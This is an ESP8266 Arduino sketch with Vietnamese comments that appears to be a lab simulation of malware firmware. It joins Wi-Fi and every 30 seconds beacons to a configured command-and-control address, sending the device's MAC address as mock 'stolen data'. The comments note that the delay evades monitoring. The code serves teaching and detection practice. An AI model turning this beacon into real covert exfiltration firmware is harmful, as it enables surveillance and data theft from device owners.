#include <ESP8266WiFi.h> // Thay đổi thư viện cho ESP8266

// --- PHẦN CẤU HÌNH ---

// 1. Thông tin đăng nhập Wi-Fi
// Thay thế bằng thông tin mạng Wi-Fi bạn muốn ESP8266 kết nối vào.
const char* ssid = "1234";
const char* password = "11111111";

// 2. Địa chỉ IP "lạ" của máy chủ Command & Control (C2)
// Đây là địa chỉ mà malware sẽ gửi dữ liệu đến.
// Để thử nghiệm, bạn có thể chạy một trình lắng nghe TCP trên máy tính của mình
// và thay địa chỉ IP này bằng địa chỉ IP của máy tính trong mạng LAN.
const char* c2_server_ip = "172.20.10.2";
const int c2_server_port = 8888; // Cổng mà máy chủ C2 đang lắng nghe

// --- HÀM THIẾT LẬP BAN ĐẦU (chạy một lần khi khởi động) ---
void setup() {
  // Khởi tạo cổng Serial để chúng ta có thể xem log trên máy tính
  Serial.begin(115200);
  delay(100); // Chờ Serial sẵn sàng

  Serial.println("--- Malware Firmware Simulation (ESP8266): KHOI DONG ---");

  // Gọi hàm để kết nối vào Wi-Fi
  connectToWiFi();
}

// --- VÒNG LẶP CHÍNH (chạy lặp đi lặp lại mãi mãi) ---
void loop() {
  // Hành vi chính của malware: Gửi dữ liệu đến máy chủ C2
  exfiltrateData();

  // Malware thường có một khoảng thời gian chờ ngẫu nhiên hoặc dài
  // để tránh bị phát hiện bởi các hệ thống giám sát mạng.
  // Ở đây, chúng ta cho nó chờ 30 giây trước khi gửi lại.
  Serial.println("Dang cho 30 giay truoc khi gui lai du lieu...");
  delay(30000);
}

// --- CÁC HÀM CHỨC NĂNG ---

/**
 * @brief Kết nối vào mạng Wi-Fi đã được cấu hình.
 * Hàm này sẽ lặp lại cho đến khi kết nối thành công.
 */
void connectToWiFi() {
  Serial.print("Dang ket noi den Wi-Fi SSID: ");
  Serial.println(ssid);

  // Bắt đầu quá trình kết nối
  WiFi.begin(ssid, password);

  // Vòng lặp chờ kết nối thành công
  int attempts = 0;
  while (WiFi.status() != WL_CONNECTED) {
    delay(500);
    Serial.print(".");
    attempts++;
    if (attempts > 30) { // Nếu không kết nối được sau 15 giây, khởi động lại
      Serial.println("\nKhong the ket noi Wi-Fi. Dang khoi dong lai...");
      ESP.restart();
    }
  }

  Serial.println("\n-------------------------------------------");
  Serial.println("KET NOI WI-FI THANH CONG!");
  Serial.print("Dia chi IP cua thiet bi (ESP8266): ");
  Serial.println(WiFi.localIP());
  Serial.println("-------------------------------------------");
}

/**
 * @brief Thực hiện hành vi gửi dữ liệu "bị đánh cắp" đến máy chủ C2.
 * Đây là chức năng cốt lõi của malware giả lập này.
 */
void exfiltrateData() {
  // Tạo một đối tượng client để thực hiện kết nối TCP
  WiFiClient client;

  Serial.println("\n[HANH VI DOC HAI] Co gang ket noi den may chu C2...");
  Serial.print("IP: ");
  Serial.print(c2_server_ip);
  Serial.print(" | Cong: ");
  Serial.println(c2_server_port);

  // Thử kết nối đến IP và cổng của C2
  if (!client.connect(c2_server_ip, c2_server_port)) {
    Serial.println("=> Ket noi den C2 THAT BAI. May chu co the dang offline.");
    return; // Thoát khỏi hàm nếu không kết nối được
  }

  Serial.println("=> Ket noi den C2 THANH CONG!");

  // Chuẩn bị một chuỗi dữ liệu giả lập là "bị đánh cắp"
  // Ví dụ: Gửi địa chỉ MAC để định danh thiết bị và một vài thông tin khác.
  String stolenData = "device_id=" + WiFi.macAddress() + "&status=active&firmware_v=1.1-malicious-8266";

  // Gửi dữ liệu đi
  client.print(stolenData);

  Serial.println("=> Da gui du lieu den C2:");
  Serial.println("   " + stolenData);

  // Đóng kết nối sau khi gửi xong
  client.stop();
  Serial.println("=> Da dong ket noi voi C2.");
}
